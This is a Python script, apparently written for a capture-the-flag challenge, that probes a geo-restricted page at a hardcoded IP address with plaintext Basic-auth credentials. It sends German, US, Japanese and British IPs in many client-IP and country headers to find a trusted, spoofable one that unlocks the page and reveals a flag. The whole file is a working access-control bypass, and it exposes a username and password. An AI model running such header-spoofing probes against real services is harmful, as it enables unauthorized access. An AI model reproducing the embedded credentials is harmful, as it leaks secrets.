#!/usr/bin/env python3
"""
Diagnostic: which header (if any) does /status/eu-region/ trust for geo?

It prints the "Your IP is from ___" line of the response for a set of
distinctive-country IPs across the common client-IP headers. If the detected
country CHANGES with a header, that header is trusted and spoofable -> then a
German IP in it will unlock the page (and its flag). If it always says Canada,
the check uses the real connection IP and cannot be bypassed from here.
"""
import base64, re
from urllib.request import Request, build_opener
from urllib.error import HTTPError, URLError

BASE = "http://54.214.7.161/status/eu-region/"
USER, PW = "jason.sun", "11ac3123896c22dffbca"
AUTH = "Basic " + base64.b64encode(f"{USER}:{PW}".encode()).decode()
FLAG = re.compile(r"VISUALPING\{[0-9a-fA-F]{16}\}")

def get(headers):
    o = build_opener()
    h = {"Authorization": AUTH, "User-Agent": "diag/1.0"}
    h.update(headers or {})
    try:
        with o.open(Request(BASE, headers=h), timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except HTTPError as e:
        try: return e.code, e.read().decode("utf-8", "replace")
        except Exception: return e.code, ""
    except URLError as e:
        return None, f"ERR {e.reason}"

def country_line(body):
    m = re.search(r"Your IP is from ([^.<]+)", body)
    if m: return m.group(1).strip()
    m = re.search(r"only visible to ([^.<]+)", body)
    return f"(no country line; {'403' if 'blocked' in body.lower() else '?'})"

IPS = {
    "US-8.8.8.8": "8.8.8.8",
    "DE-217.0.0.1": "217.0.0.1",
    "DE-78.46.10.20": "78.46.10.20",
    "DE-91.0.0.1": "91.0.0.1",
    "JP-202.12.29.1": "202.12.29.1",
    "GB-81.2.69.142": "81.2.69.142",
}
HEADER_NAMES = ["X-Forwarded-For", "X-Real-IP", "CF-Connecting-IP", "True-Client-IP",
                "Fastly-Client-IP", "X-Client-IP", "Forwarded", "X-Originating-IP"]

st0, b0 = get({})
print(f"baseline (no header): HTTP {st0}  country={country_line(b0)}  flag={FLAG.findall(b0) or '-'}")
print("-"*70)
win = None
for hn in HEADER_NAMES:
    row = []
    for label, ip in IPS.items():
        val = f"for={ip}" if hn == "Forwarded" else ip
        st, body = get({hn: val})
        c = country_line(body); fl = FLAG.findall(body)
        row.append(f"{label.split('-')[0]}:{c}")
        if fl:
            print(f"*** FLAG via {hn}={ip}: {fl}")
            win = (hn, ip, fl)
        if st == 200 and st0 != 200:
            print(f"*** UNLOCKED (200) via {hn}={ip}")
    print(f"{hn:20} -> {' | '.join(row)}")
print("-"*70)
# Also try country-code headers
for hn in ["CF-IPCountry", "X-Country", "X-Country-Code", "X-Geo-Country",
           "X-GeoIP-Country", "X-AppEngine-Country", "CloudFront-Viewer-Country"]:
    st, body = get({hn: "DE"})
    print(f"{hn}=DE -> HTTP {st}  country={country_line(body)}  flag={FLAG.findall(body) or '-'}")
print("="*70)
print("READ THE COUNTRY COLUMN: if any header made it say Germany/United States/etc,")
print("that header is trusted and a DE IP there unlocks the flag. If every cell says")
print("Canada, the geo check uses the real connection IP and can't be bypassed here.")
